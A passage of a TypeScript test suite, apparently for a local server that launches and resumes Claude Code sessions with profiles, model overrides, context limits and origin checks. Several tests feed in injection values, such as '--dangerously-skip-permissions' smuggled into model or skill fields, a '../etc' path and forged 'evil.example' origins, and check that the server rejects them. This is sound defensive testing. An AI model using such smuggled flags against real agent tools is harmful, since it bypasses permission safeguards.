    const woken = exited(0, 'backgrounded · 99999999 · pitwall-test-stopped (idle — send a prompt to start)\n');
    const started = await startWith(configured(), fakeRunner(backgrounded('99999999', 'pitwall-test-stopped'), woken), {}, fakeIndexer(snapshotWith(stopped)), agents);
    expect((await spawnAsPage(started, { cwd: repo, prompt: 'go' })).status).toBe(201);
    expect((await postAsPage(started, resumePath(STOPPED_ID))).status).toBe(200);
    expect(started.run.calls[1]?.args).toEqual(['--resume', STOPPED_ID, '--bg']);
    expect(started.run.calls[1]?.options.env.CLAUDE_CODE_SUBAGENT_MODEL).toBe('haiku');
  });

  it('GET answers each layer and what applies; POST replaces the overrides and answers the same', async () => {
    const started = await startWith(configured());
    const port = started.server.port;
    const read = await get(port, WORK_PATH, { authorization: `Bearer ${started.apiKey}`, origin: origin(port) });
    expect(read.status).toBe(200);
    expect(read.headers['cache-control']).toBe('no-store');
    expect(read.json).toMatchObject({
      builtIn: { session: {}, subagents: {}, supervisor: { model: 'claude-opus-5-5' }, recaps: { model: 'claude-haiku-5-5' }, relay: { model: 'haiku' } },
      config: { session: { model: 'opus', effort: 'high' }, subagents: { model: 'haiku' } },
      overrides: { session: {}, subagents: {}, supervisor: {}, recaps: {}, relay: {} },
      effective: { session: { model: 'opus', effort: 'high' }, recaps: { model: 'claude-haiku-5-5' } },
      configFile: '/home/example/.pitwall/config.json',
    });
    const write = await postAsPage(started, WORK_PATH, { overrides: { recaps: { effort: 'low' }, supervisor: { model: 'sonnet', effort: 'medium' } } });
    expect(write.status).toBe(200);
    expect(write.json).toMatchObject({
      overrides: { recaps: { effort: 'low' }, supervisor: { model: 'sonnet', effort: 'medium' }, session: {} },
      effective: { recaps: { model: 'claude-haiku-5-5', effort: 'low' }, supervisor: { model: 'sonnet', effort: 'medium' } },
    });
    // The whole set replaces the last.
    const cleared = await postAsPage(started, WORK_PATH, { overrides: {} });
    expect((cleared.json as { effective: { supervisor: unknown } }).effective.supervisor).toEqual({ model: 'claude-opus-5-5' });
  });

  describe('work profiles (W155)', () => {
    /** The W119 config, and a config file's profiles: Review replaced with a skill, and one of its own. */
    const profiled = (): WorkStore =>
      createWorkStore({
        config: { ...emptyChoices(), session: { model: 'opus', effort: 'high' }, subagents: { model: 'haiku' } },
        profiles: [
          { name: 'Review', model: 'sonnet', effort: 'high', subagentModel: 'sonnet', skill: 'agent-roles:role-reviewer', source: 'config' },
          { name: 'Bare', skill: 'handoff', source: 'config' },
          { name: 'Inherit', subagentModel: 'default', source: 'config' },
        ],
      });

    it("a profile's model, effort and sub-agents' model, as CLAUDE_CODE_SUBAGENT_MODEL, a default and never forced", async () => {
      const started = await startWith(profiled());
      expect((await spawnAsPage(started, { cwd: repo, prompt: 'go', profile: 'Security review' })).status).toBe(201);
      const [call] = started.run.calls;
      expect(call?.args).toEqual(['--bg', '--model', 'claude-opus-5-5', '--effort', 'xhigh', '--', 'go']);
      expect(call?.options.env.CLAUDE_CODE_SUBAGENT_MODEL).toBe('opus');
      expect(Object.keys(call?.options.env ?? {}).some((name) => /FORCE/i.test(name))).toBe(false);
    });

    it("puts the server's profile's skill at the start of the first prompt, as typed, before the attachments' lines", async () => {
      const started = await startWith(profiled(), fakeRunner(backgrounded(), backgrounded()));
      await spawnAsPage(started, { cwd: repo, prompt: 'Review PR 12', profile: 'Review' });
      await spawnAsPage(started, { cwd: repo, prompt: '-p go', profile: 'Bare' });
      expect(started.run.calls.map((call) => call.args)).toEqual([
        ['--bg', '--model', 'sonnet', '--effort', 'high', '--', '/agent-roles:role-reviewer Review PR 12'],
        // No model or effort in the profile: the defaults for sessions, field by field, and their sub-agents'.
        ['--bg', '--model', 'opus', '--effort', 'high', '--', '/handoff -p go'],
      ]);
      expect(started.run.calls.map((call) => call.options.env.CLAUDE_CODE_SUBAGENT_MODEL)).toEqual(['sonnet', 'haiku']);
    });

    it("the request's own model, effort and sub-agents' model win over the profile's (New session's Customized); its skill still applies", async () => {
      const started = await startWith(profiled(), fakeRunner(backgrounded(), backgrounded()));
      await spawnAsPage(started, { cwd: repo, prompt: 'go', profile: 'Review', effort: 'max' });
      await spawnAsPage(started, { cwd: repo, prompt: 'go', profile: 'Review', model: 'opus', effort: 'high', subagentModel: 'haiku' });
      const [first, second] = started.run.calls;
      expect(first?.args).toEqual(['--bg', '--model', 'sonnet', '--effort', 'max', '--', '/agent-roles:role-reviewer go']);
      expect(first?.options.env.CLAUDE_CODE_SUBAGENT_MODEL).toBe('sonnet');
      expect(second?.args).toEqual(['--bg', '--model', 'opus', '--effort', 'high', '--', '/agent-roles:role-reviewer go']);
      expect(second?.options.env.CLAUDE_CODE_SUBAGENT_MODEL).toBe('haiku');
      expect(Object.keys(second?.options.env ?? {}).some((name) => /FORCE/i.test(name))).toBe(false);
    });

    it("the request's sub-agents' model on Claude Code's default drops the inherited environment's, over the profile's (W180, I2)", async () => {
      const env = { PATH: '/usr/bin', CLAUDE_CODE_SUBAGENT_MODEL: 'fable', CLAUDE_CODE_SUBAGENT_MODEL_FORCE: '1' };
      const started = await startWith(profiled(), fakeRunner(backgrounded()), env);
      await spawnAsPage(started, { cwd: repo, prompt: 'go', profile: 'Review', subagentModel: 'default' });
      expect(started.run.calls[0]?.options.env).not.toHaveProperty('CLAUDE_CODE_SUBAGENT_MODEL');
      expect(started.run.calls[0]?.options.env).not.toHaveProperty('CLAUDE_CODE_SUBAGENT_MODEL_FORCE');
    });

    it("refuses a sub-agents' model W119 wouldn't allow for sub-agents, and never quotes it; nothing starts", async () => {
      const started = await startWith(profiled());
      for (const subagentModel of ['opusplan', 'sonnet[1m]', 'best', 'opus --x', 'claude-opus-5-5\n', `claude-opus-${'5-'.repeat(40)}5`, '', 1, null, ['opus']]) {
        const res = await spawnAsPage(started, { cwd: repo, prompt: 'go', profile: 'Build', subagentModel });
        expect(res.status, JSON.stringify(subagentModel)).toBe(400);
        expect((res.json as { error: string }).error).toBe(`The sub-agents' model ${modelProblem('subagents')}.`);
      }
      expect(started.run.calls).toEqual([]);
    });

    it("a profile's sub-agents on Claude Code's default drop the inherited environment's, over the defaults' (W180, I2)", async () => {
      const env = { PATH: '/usr/bin', CLAUDE_CODE_SUBAGENT_MODEL: 'fable' };
      const started = await startWith(profiled(), fakeRunner(backgrounded()), env);
      await spawnAsPage(started, { cwd: repo, prompt: 'go', profile: 'Inherit' });
      expect(started.run.calls[0]?.options.env).not.toHaveProperty('CLAUDE_CODE_SUBAGENT_MODEL');
    });

    it("refuses a profile the server doesn't have, by its exact name, and never quotes it; nothing starts", async () => {
      const started = await startWith(profiled());
      for (const profile of ['review', 'Nope', '', 'x'.repeat(65), 1, null, { name: 'Review' }, ['Review']]) {
        const res = await spawnAsPage(started, { cwd: repo, prompt: 'go', profile });
        expect(res.status, JSON.stringify(profile)).toBe(400);
        expect((res.json as { error: string }).error).toBe("That profile isn't one pitwall has. Reopen New session to see the profiles now.");
      }
      expect(started.run.calls).toEqual([]);
    });

    it("takes no skill from the request, with a profile or without: only the server's profile's", async () => {
      const started = await startWith(profiled(), fakeRunner(backgrounded(), backgrounded()));
      const evil = { skill: 'evil --dangerously-skip-permissions', profileSkill: 'evil', subagent: 'opus' };
      expect((await spawnAsPage(started, { cwd: repo, prompt: 'go', profile: 'Build', ...evil })).status).toBe(201);
      expect((await spawnAsPage(started, { cwd: repo, prompt: 'go', profile: 'Review', ...evil, skill: 'handoff' })).status).toBe(201);
      expect(started.run.calls.map((call) => call.args)).toEqual([
        ['--bg', '--model', 'claude-opus-5-5', '--effort', 'high', '--', 'go'],
        ['--bg', '--model', 'sonnet', '--effort', 'high', '--', '/agent-roles:role-reviewer go'],
      ]);
      expect(started.run.calls[0]?.options.env.CLAUDE_CODE_SUBAGENT_MODEL).toBe('sonnet');
    });

    it('without a profile, spawn is as before W155: the defaults, and no skill', async () => {
      const started = await startWith(profiled());
      await spawnAsPage(started, { cwd: repo, prompt: 'go' });
      expect(started.run.calls[0]?.args).toEqual(['--bg', '--model', 'opus', '--effort', 'high', '--', 'go']);
      expect(started.run.calls[0]?.options.env.CLAUDE_CODE_SUBAGENT_MODEL).toBe('haiku');
    });

    it("no profile, as the supervisor's new sessions, gets pitwall's defaults for sessions and their sub-agents, Preferences' overrides included, and keeps no record", async () => {
      const work = profiled();
      expect(work.update({ overrides: { session: { effort: 'low' }, subagents: { model: 'sonnet' } } }).ok).toBe(true);
      const launches = new SessionLaunches();
      const run = fakeRunner(backgrounded());
      const server = await startServerWithInternals({ indexer: fakeIndexer(), token: TOKEN, webRoot, port: 0, work }, { actions: { pluginDir: false, run, env: {}, agents: fakeAgents(), launches } });
      running.push(server);
      const started = { server, apiKey: await apiKeyOf(server.port), run };
      expect((await spawnAsPage(started, { cwd: repo, prompt: 'go' })).status).toBe(201);
      expect(run.calls[0]?.args).toEqual(['--bg', '--model', 'opus', '--effort', 'low', '--', 'go']);
      expect(run.calls[0]?.options.env.CLAUDE_CODE_SUBAGENT_MODEL).toBe('sonnet');
      expect(launches.size).toBe(0);
    });

    it("records what was used, the sub-agents' model included, and Customized for any field that isn't the profile's", async () => {
      const store = profiled();
      const check = async (body: Record<string, unknown>) => {
        const result = await validateSpawnRequest({ cwd: repo, prompt: 'go', ...body }, [root], undefined, (name) => store.profile(name));
        if (!result.ok) throw new Error(result.error);
        return launchOf(withSessionWork(result.spawn, store));
      };
      expect(await check({ profile: 'Review', model: 'sonnet', effort: 'high', subagentModel: 'sonnet' })).toEqual({ profile: 'Review', model: 'sonnet', effort: 'high', subagentModel: 'sonnet' });
      expect(await check({ profile: 'Review', model: 'sonnet', effort: 'high', subagentModel: 'haiku' })).toEqual({ profile: 'Review', custom: true, model: 'sonnet', effort: 'high', subagentModel: 'haiku' });
      expect(await check({ profile: 'Review', model: 'opus' })).toEqual({ profile: 'Review', custom: true, model: 'opus', effort: 'high', subagentModel: 'sonnet' });
      // Omitted: the profile's, then the defaults'.
      expect(await check({ profile: 'Bare' })).toEqual({ profile: 'Bare', model: 'opus', effort: 'high', subagentModel: 'haiku' });
    });

    describe('resume keeps the profile it started with (Phil, 2026-11-09)', () => {
      const STOPPED_ID = '99999999-9999-4999-8999-999999999999';
      const stopped = () => session({ sessionId: STOPPED_ID, shortId: '99999999', name: 'pitwall-test-stopped', alive: false, finished: true, state: 'stopped' });
      const agents = () => fakeAgents({ ok: true, rows: [agentRow(STOPPED_ID, { kind: 'background', shortId: '99999999', pid: undefined, state: 'stopped' })] });
      const woken = () => exited(0, 'backgrounded · 99999999 · pitwall-test-stopped (idle — send a prompt to start)\n');

      async function startHome(work: WorkStore, run: ReturnType<typeof fakeRunner>, pitwallHome?: string): Promise<Started> {
        const server = await startServerWithInternals(
          { indexer: fakeIndexer(snapshotWith(stopped())), token: TOKEN, webRoot, port: 0, work, ...(pitwallHome === undefined ? {} : { pitwallHome }) },
          { actions: { pluginDir: false, run, env: {}, agents: agents() } },
        );
        running.push(server);
        return { server, apiKey: await apiKeyOf(server.port), run };
      }

      it("resumes on the profile's model, effort and sub-agents, over the defaults, and never runs its skill again", async () => {
        const started = await startHome(profiled(), fakeRunner(backgrounded('99999999', 'pitwall-test-stopped'), woken(), woken()));
        expect((await spawnAsPage(started, { cwd: repo, prompt: 'Review PR 12', profile: 'Review' })).status).toBe(201);
        expect(started.run.calls[0]?.args.at(-1)).toBe('/agent-roles:role-reviewer Review PR 12');
        expect((await postAsPage(started, resumePath(STOPPED_ID))).status).toBe(200);
        const resume = started.run.calls[1];
        expect(resume?.args).toEqual(['--resume', STOPPED_ID, '--bg']);
        expect(resume?.options.env.CLAUDE_CODE_SUBAGENT_MODEL).toBe('sonnet');
        expect(resume?.args.join(' ')).not.toMatch(/role-reviewer/);
        // Again, after the first resume moved its record: the same.
        expect((await postAsPage(started, resumePath(STOPPED_ID))).status).toBe(200);
        expect(started.run.calls[2]?.args).toEqual(['--resume', STOPPED_ID, '--bg']);
      });

      it('keeps what Customized used, and a profile whose sub-agents are on Claude Code\'s default leaves the variable alone', async () => {
        const started = await startHome(profiled(), fakeRunner(backgrounded('99999999', 'pitwall-test-stopped'), woken()));
        expect((await spawnAsPage(started, { cwd: repo, prompt: 'go', profile: 'Inherit', model: 'haiku', effort: 'low' })).status).toBe(201);
        expect((await postAsPage(started, resumePath(STOPPED_ID))).status).toBe(200);
        expect(started.run.calls[1]?.args).toEqual(['--resume', STOPPED_ID, '--bg']);
        expect(started.run.calls[1]?.options.env.CLAUDE_CODE_SUBAGENT_MODEL).toBeUndefined();
      });

      it("keeps the sub-agents' model Customized chose, and resumes on it", async () => {
        const started = await startHome(profiled(), fakeRunner(backgrounded('99999999', 'pitwall-test-stopped'), woken()));
        expect((await spawnAsPage(started, { cwd: repo, prompt: 'go', profile: 'Review', model: 'sonnet', effort: 'high', subagentModel: 'haiku' })).status).toBe(201);
        expect((await postAsPage(started, resumePath(STOPPED_ID))).status).toBe(200);
        expect(started.run.calls[1]?.args).toEqual(['--resume', STOPPED_ID, '--bg']);
        expect(started.run.calls[1]?.options.env.CLAUDE_CODE_SUBAGENT_MODEL).toBe('haiku');
      });

      it('survives a restart: a new pitwall on the same home resumes it on the profile, though its run never started it', async () => {
        const home = await mkdtemp(join(tmpdir(), 'pitwall-test-launch-home-'));
        try {
          const first = await startHome(profiled(), fakeRunner(backgrounded('99999999', 'pitwall-test-stopped')), home);
          expect((await spawnAsPage(first, { cwd: repo, prompt: 'go', profile: 'Security review' })).status).toBe(201);
          await first.server.close();
          const second = await startHome(profiled(), fakeRunner(woken()), home);
          expect((await postAsPage(second, resumePath(STOPPED_ID))).status).toBe(200);
          expect(second.run.calls[0]?.args).toEqual(['--resume', STOPPED_ID, '--bg']);
          expect(second.run.calls[0]?.options.env.CLAUDE_CODE_SUBAGENT_MODEL).toBe('opus');
        } finally {
          await rm(home, { recursive: true, force: true });
        }
      });

      it('finds it by its session id once linked, when Claude Code no longer lists its job and it shows as an ended session', async () => {
        const snap = snapshotWith(stopped());
        const run = fakeRunner(backgrounded('99999999', 'pitwall-test-stopped'), woken(), exited(0, 'backgrounded · 77777777 · pitwall-test-stopped\n'));
        const fakeAgentList = agents();
        const server = await startServerWithInternals({ indexer: fakeIndexer(snap), token: TOKEN, webRoot, port: 0, work: profiled() }, { actions: { pluginDir: false, run, env: {}, agents: fakeAgentList } });
        running.push(server);
        const started = { server, apiKey: await apiKeyOf(server.port), run };
        expect((await spawnAsPage(started, { cwd: repo, prompt: 'go', profile: 'Docs' })).status).toBe(201);
        expect((await postAsPage(started, resumePath(STOPPED_ID))).status).toBe(200);
        // Its job removed: listed from its transcript, as an ended interactive session with no short id.
        snap.groups[0]!.sessions = snap.groups[0]!.sessions.map((one) =>
          one.sessionId === STOPPED_ID ? session({ sessionId: STOPPED_ID, name: 'pitwall-test-stopped', kind: 'interactive', alive: false, ended: true, finished: true, pid: undefined }) : one,
        );
        fakeAgentList.result = { ok: true, rows: [] };
        expect((await postAsPage(started, resumePath(STOPPED_ID))).status).toBe(200);
        expect(run.calls[2]?.args).toEqual(['--resume', STOPPED_ID, '--bg', '--model', 'sonnet', '--effort', 'medium']);
        expect(run.calls[2]?.options.env.CLAUDE_CODE_SUBAGENT_MODEL).toBe('sonnet');
      });

      it('with no record, a session this pitwall started without a profile resumes on the defaults, as before', async () => {
        const started = await startHome(profiled(), fakeRunner(backgrounded('99999999', 'pitwall-test-stopped'), woken()));
        expect((await spawnAsPage(started, { cwd: repo, prompt: 'go' })).status).toBe(201);
        expect((await postAsPage(started, resumePath(STOPPED_ID))).status).toBe(200);
        expect(started.run.calls[1]?.args).toEqual(['--resume', STOPPED_ID, '--bg']);
        expect(started.run.calls[1]?.options.env.CLAUDE_CODE_SUBAGENT_MODEL).toBe('haiku');
      });
    });

    it('GET lists the profiles: the built-ins, replaced in place, then the config file\'s', async () => {
      const started = await startWith(profiled());
      const port = started.server.port;
      const read = await get(port, WORK_PATH, { authorization: `Bearer ${started.apiKey}`, origin: origin(port) });
      const profiles = (read.json as { profiles: { name: string; source: string; skill?: string }[] }).profiles;
      expect(profiles.map((profile) => `${profile.name}:${profile.source}`)).toEqual(['Build:built-in', 'Review:config', 'Security review:built-in', 'Docs:built-in', 'Bare:config', 'Inherit:config']);
      expect(profiles[1]?.skill).toBe('agent-roles:role-reviewer');
    });
  });

  it('POST refuses a value Claude Code would refuse or ignore, saying which, and keeps the overrides it had', async () => {
    const work = configured();
    const started = await startWith(work);
    expect((await postAsPage(started, WORK_PATH, { overrides: { relay: { model: 'sonnet' } } })).status).toBe(200);
    const cases: [unknown, RegExp][] = [
      [{ overrides: { session: { model: 'opus --dangerously-skip-permissions' } } }, /"overrides.session.model" must be a Claude Code model/],
      [{ overrides: { recaps: { effort: 'ultracode' } } }, /"overrides.recaps.effort" must be low, medium, high, xhigh or max/],
      [{ overrides: { subagents: { effort: 'low' } } }, /"overrides.subagents.effort" can't be set: Claude Code has no effort setting for a session's sub-agents/],
      [{ overrides: { subagents: { model: 'opusplan' } } }, /"overrides.subagents.model" must be a Claude Code model: opus, sonnet, haiku or fable/],
      [{ overrides: { everything: { model: 'opus' } } }, /"overrides.everything" isn't a setting pitwall knows/],
      [{ overrides: { session: { model: 'opus', temperature: 1 } } }, /"overrides.session.temperature" isn't a setting/],
      [{ overrides: [] }, /"overrides" must be an object/],
      [{}, /The body must be/],
    ];
    for (const [body, error] of cases) {
      const res = await postAsPage(started, WORK_PATH, body);
      expect(res.status, JSON.stringify(body)).toBe(400);
      expect((res.json as { error: string }).error).toMatch(error);
    }
    expect(work.choice('relay')).toEqual({ model: 'sonnet' });
  });

  it("POST needs the apiKey, this server's Origin and Host; GET the token or the apiKey", async () => {
    const work = configured();
    const started = await startWith(work);
    const port = started.server.port;
    const body = JSON.stringify({ overrides: { session: { model: 'haiku' } } });
    const json = { 'content-type': 'application/json' };
    // The raw token, even from this Origin; the apiKey without an Origin, or from another; no credential; another Host.
    expect((await post(port, WORK_PATH, body, { ...json, authorization: `Bearer ${TOKEN}`, origin: origin(port) })).status).toBe(403);
    for (const value of [undefined, 'http://evil.example', `http://localhost:${port}`]) {
      const headers: Record<string, string> = { ...json, authorization: `Bearer ${started.apiKey}` };
      if (value !== undefined) headers.origin = value;
      expect((await post(port, WORK_PATH, body, headers)).status, String(value)).toBe(403);
    }
    expect((await post(port, WORK_PATH, body, { ...json, origin: origin(port) })).status).toBe(401);
    expect((await post(port, WORK_PATH, body, { ...json, authorization: `Bearer ${started.apiKey}`, origin: origin(port), host: `localhost:${port}` })).status).toBe(403);
    expect((await post(port, WORK_PATH, body, { authorization: `Bearer ${started.apiKey}`, origin: origin(port), 'content-type': 'text/plain' })).status).toBe(415);
    expect(work.choice('session')).toEqual({ model: 'opus', effort: 'high' });
    expect((await get(port, WORK_PATH, {})).status).toBe(401);
    expect((await get(port, WORK_PATH, { authorization: `Bearer ${TOKEN}` })).status).toBe(200);
    expect((await get(port, WORK_PATH, { authorization: `Bearer ${TOKEN}`, origin: 'http://evil.example' })).status).toBe(403);
    expect((await get(port, WORK_PATH, { authorization: `Bearer ${TOKEN}`, host: `localhost:${port}` })).status).toBe(403);
  });

  describe('context limits (W246)', () => {
    async function startLimits(limits: ContextLimitStore) {
      const server = await startServerWithInternals({ indexer: fakeIndexer(), token: TOKEN, webRoot, port: 0, work: configured(), contextLimits: limits }, { actions: { pluginDir: false, run: fakeRunner(backgrounded()), env: {}, agents: fakeAgents() } });
      running.push(server);
      return { server, apiKey: await apiKeyOf(server.port), run: fakeRunner(backgrounded()) };
    }

    it('GET answers each layer; POST replaces the overrides, tells subscribers, and refuses a bad limit', async () => {
      const limits = createContextLimitStore({ config: { subagents: 300_000 }, configFile: '/home/example/.pitwall/config.json' });
      const heard: unknown[] = [];
      limits.subscribe((now) => heard.push(now));
      const started = await startLimits(limits);
      const port = started.server.port;
      const read = await get(port, CONTEXT_LIMITS_PATH, { authorization: `Bearer ${started.apiKey}`, origin: origin(port) });
      expect(read.status).toBe(200);
      expect(read.headers['cache-control']).toBe('no-store');
      expect(read.json).toEqual({ builtIn: { handoff: 200_000, subagents: 200_000, supervisor: 100_000 }, config: { subagents: 300_000 }, overrides: {}, effective: { handoff: 200_000, subagents: 300_000, supervisor: 100_000 }, configFile: '/home/example/.pitwall/config.json' });
      const write = await postAsPage(started, CONTEXT_LIMITS_PATH, { overrides: { handoff: 400_000 } });
      expect(write.status).toBe(200);
      expect(write.json).toMatchObject({ overrides: { handoff: 400_000 }, effective: { handoff: 400_000, subagents: 300_000, supervisor: 100_000 } });
      expect(heard).toEqual([{ handoff: 400_000, subagents: 300_000, supervisor: 100_000 }]);
      for (const overrides of [{ handoff: 10 }, { handoff: 2_000_000 }, { handoff: '400000' }, { handoff: 400_000.5 }, { other: 1 }, []]) {
        const refused = await postAsPage(started, CONTEXT_LIMITS_PATH, { overrides });
        expect(refused.status, JSON.stringify(overrides)).toBe(400);
        expect((refused.json as { error: string }).error).not.toContain('2000000');
      }
      expect((await postAsPage(started, CONTEXT_LIMITS_PATH, { limits: {} })).status).toBe(400);
      expect(limits.limits()).toEqual({ handoff: 400_000, subagents: 300_000, supervisor: 100_000 });
      // The supervisor's (W179) is one more limit, and tells subscribers too.
      const supervisor = await postAsPage(started, CONTEXT_LIMITS_PATH, { overrides: { handoff: 400_000, supervisor: 75_000 } });
      expect(supervisor.json).toMatchObject({ effective: { handoff: 400_000, subagents: 300_000, supervisor: 75_000 } });
      expect(heard).toHaveLength(2);
      await postAsPage(started, CONTEXT_LIMITS_PATH, { overrides: { handoff: 400_000 } });
      expect(heard).toHaveLength(3);
      // The same answer again tells no one.
      await postAsPage(started, CONTEXT_LIMITS_PATH, { overrides: { handoff: 400_000 } });
      expect(heard).toHaveLength(3);
    });

    it("POST needs the apiKey, this server's Origin and Host; GET the token or the apiKey", async () => {
      const limits = createContextLimitStore();
      const started = await startLimits(limits);
      const port = started.server.port;
      const body = JSON.stringify({ overrides: { handoff: 400_000 } });
      const json = { 'content-type': 'application/json' };
      expect((await post(port, CONTEXT_LIMITS_PATH, body, { ...json, authorization: `Bearer ${TOKEN}`, origin: origin(port) })).status).toBe(403);
      for (const value of [undefined, 'http://evil.example', `http://localhost:${port}`]) {
        const headers: Record<string, string> = { ...json, authorization: `Bearer ${started.apiKey}` };
        if (value !== undefined) headers.origin = value;
        expect((await post(port, CONTEXT_LIMITS_PATH, body, headers)).status, String(value)).toBe(403);
      }
      expect((await post(port, CONTEXT_LIMITS_PATH, body, { ...json, origin: origin(port) })).status).toBe(401);
      expect((await post(port, CONTEXT_LIMITS_PATH, body, { ...json, authorization: `Bearer ${started.apiKey}`, origin: origin(port), host: `localhost:${port}` })).status).toBe(403);
      expect((await post(port, CONTEXT_LIMITS_PATH, body, { authorization: `Bearer ${started.apiKey}`, origin: origin(port), 'content-type': 'text/plain' })).status).toBe(415);
      // Over 1 KiB: 413, and nothing changes.
      const huge = JSON.stringify({ overrides: { handoff: 400_000 }, pad: 'x'.repeat(1100) });
      expect((await post(port, CONTEXT_LIMITS_PATH, huge, { ...json, authorization: `Bearer ${started.apiKey}`, origin: origin(port) })).status).toBe(413);
      expect(limits.limits().handoff).toBe(200_000);
      expect((await get(port, CONTEXT_LIMITS_PATH, {})).status).toBe(401);
      expect((await get(port, CONTEXT_LIMITS_PATH, { authorization: `Bearer ${TOKEN}` })).status).toBe(200);
      expect((await get(port, CONTEXT_LIMITS_PATH, { authorization: `Bearer ${TOKEN}`, origin: 'http://evil.example' })).status).toBe(403);
    });
  });

  describe('the hand-off mode (W217)', () => {
    async function startModes(modes: HandoffModeStore) {
      const server = await startServerWithInternals({ indexer: fakeIndexer(), token: TOKEN, webRoot, port: 0, work: configured(), handoffMode: modes }, { actions: { pluginDir: false, run: fakeRunner(backgrounded()), env: {}, agents: fakeAgents() } });
      running.push(server);
      return { server, apiKey: await apiKeyOf(server.port), run: fakeRunner(backgrounded()) };
    }

    it("GET answers each layer; POST sets or clears the override and refuses a bad one; a thread's is set only for a listed session", async () => {
      const modes = new HandoffModeStore({ config: 'off', configFile: '/home/example/.pitwall/config.json' });
      const started = await startModes(modes);
      const port = started.server.port;
      const read = await get(port, HANDOFF_MODE_PATH, { authorization: `Bearer ${started.apiKey}`, origin: origin(port) });
      expect(read.status).toBe(200);
      expect(read.headers['cache-control']).toBe('no-store');
      expect(read.json).toEqual({ builtIn: 'ask', config: 'off', effective: 'off', configFile: '/home/example/.pitwall/config.json' });
      const write = await postAsPage(started, HANDOFF_MODE_PATH, { override: 'auto' });
      expect(write.status).toBe(200);
      expect(write.json).toMatchObject({ override: 'auto', effective: 'auto' });
      for (const body of [{ override: 'yes' }, { override: 1 }, { mode: 'ask' }, { override: 'ask', extra: 1 }, []]) {
        expect((await postAsPage(started, HANDOFF_MODE_PATH, body)).status, JSON.stringify(body)).toBe(400);
      }
      expect(modes.mode()).toBe('auto');
      expect((await postAsPage(started, HANDOFF_MODE_PATH, { override: null })).json).toMatchObject({ effective: 'off' });
      expect(modes.settings().override).toBeUndefined();

      const thread = await postAsPage(started, HANDOFF_THREAD_PATH, { sessionId: BG_ID, mode: 'auto' });
      expect(thread.status).toBe(200);
      expect(thread.json).toEqual({ thread: BG_ID, mode: 'auto', effective: 'auto' });
      expect(modes.threadMode(BG_ID, undefined)).toBe('auto');
      expect((await postAsPage(started, HANDOFF_THREAD_PATH, { sessionId: '5e66fcb3-0000-4000-8000-0000000009ff', mode: 'off' })).status).toBe(404);
      for (const body of [{ sessionId: 'not-an-id', mode: 'off' }, { sessionId: BG_ID, mode: 'on' }, { sessionId: BG_ID }, { sessionId: BG_ID, mode: 'off', more: 1 }]) {
        expect((await postAsPage(started, HANDOFF_THREAD_PATH, body)).status, JSON.stringify(body)).toBe(400);
      }
      expect((await postAsPage(started, HANDOFF_THREAD_PATH, { sessionId: BG_ID, mode: null })).json).toEqual({ thread: BG_ID, effective: 'off' });
    });

    it("answers 500 when a thread's choice couldn't be saved, so the page says so (W217's last check)", async () => {
      const dir = await mkdtemp(join(tmpdir(), 'pitwall-handoff-unsaved-'));
      const started = await startModes(new HandoffModeStore({ home: dir }));
      await chmod(dir, 0o500);
      try {
        const answer = await postAsPage(started, HANDOFF_THREAD_PATH, { sessionId: BG_ID, mode: 'ask' });
        expect(answer.status).toBe(500);
        expect(answer.json).toEqual({ error: "pitwall couldn't save this thread's hand-off mode. Try again." });
      } finally {
        await chmod(dir, 0o700);
        await rm(dir, { recursive: true, force: true });
      }
    });

    it("POST needs the apiKey, this server's Origin and Host, and JSON; GET the token or the apiKey", async () => {
      const started = await startModes(new HandoffModeStore());
      const port = started.server.port;
      const json = { 'content-type': 'application/json' };
      for (const [path, payload] of [[HANDOFF_MODE_PATH, { override: 'off' }], [HANDOFF_THREAD_PATH, { sessionId: BG_ID, mode: 'off' }]] as const) {
        const body = JSON.stringify(payload);
        expect((await post(port, path, body, { ...json, authorization: `Bearer ${TOKEN}`, origin: origin(port) })).status).toBe(403);
        for (const value of [undefined, 'http://evil.example', `http://localhost:${port}`]) {
          const headers: Record<string, string> = { ...json, authorization: `Bearer ${started.apiKey}` };
          if (value !== undefined) headers.origin = value;
          expect((await post(port, path, body, headers)).status, String(value)).toBe(403);
        }
        expect((await post(port, path, body, { ...json, origin: origin(port) })).status).toBe(401);
        expect((await post(port, path, body, { ...json, authorization: `Bearer ${started.apiKey}`, origin: origin(port), host: `localhost:${port}` })).status).toBe(403);
        expect((await post(port, path, body, { authorization: `Bearer ${started.apiKey}`, origin: origin(port), 'content-type': 'text/plain' })).status).toBe(415);
        expect((await post(port, path, JSON.stringify({ override: 'x'.repeat(2048) }), { ...json, authorization: `Bearer ${started.apiKey}`, origin: origin(port) })).status).toBe(413);
      }
      expect((await get(port, HANDOFF_MODE_PATH, {})).status).toBe(401);
      expect((await get(port, HANDOFF_MODE_PATH, { authorization: `Bearer ${TOKEN}` })).status).toBe(200);
      expect((await get(port, HANDOFF_MODE_PATH, { authorization: `Bearer ${TOKEN}`, origin: 'http://evil.example' })).status).toBe(403);
      expect((await get(port, HANDOFF_MODE_PATH, { authorization: `Bearer ${TOKEN}`, host: `localhost:${port}` })).status).toBe(403);
    });
  });
});

describe('spawn: a worker’s paragraph about its lead (W218 piece 2)', () => {
  const LEAD = '0a0a0a0a-0a0a-4a0a-8a0a-0a0a0a0a0a0a';
  const brief = 'Your lead is the session named "pitwall-test-lead". (made-up paragraph)';

  it('adds the server’s paragraph after the prompt and before attachment lines, never text from the page', () => {
    expect(spawnPrompt({ prompt: 'Do the thing', brief, attachments: [{ id: 'att1', name: 'a.png', file: '/tmp/pitwall-test/a.png', dir: '/tmp/pitwall-test' }] })).toBe(`Do the thing\n\n${brief}\n\n@/tmp/pitwall-test/a.png`);
    expect(spawnPrompt({ prompt: 'Do the thing' })).toBe('Do the thing');
  });

  it('puts the paragraph in claude’s arguments for a lead the server names', async () => {
    const asked: string[] = [];
    const started = await start(fakeRunner(backgrounded()), { workerBrief: (id) => (asked.push(id), { ok: true, leadId: id, leadName: 'pitwall-test-lead', text: brief }) });
    const res = await spawnAsPage(started, { ...valid(), lead: LEAD, leadName: 'pitwall-test-lead', brief: 'text from the page' });
    expect(res.status).toBe(201);
    expect(asked).toEqual([LEAD]);
    expect(started.run.calls[0]?.args.at(-1)).toBe(`Reply with: ready\n\n${brief}`);
    expect(JSON.stringify(started.run.calls[0]?.args)).not.toContain('text from the page');
  });

  it('answers 400 for a lead that isn’t a session id, and 409 when the server can’t name it, starting nothing', async () => {
    const started = await start(fakeRunner(backgrounded()), { workerBrief: () => ({ ok: false, error: 'pitwall can’t name that lead.' }) });
    for (const lead of ['../etc', 42, null, LEAD.toUpperCase()]) expect((await spawnAsPage(started, { ...valid(), lead })).status, String(lead)).toBe(400);
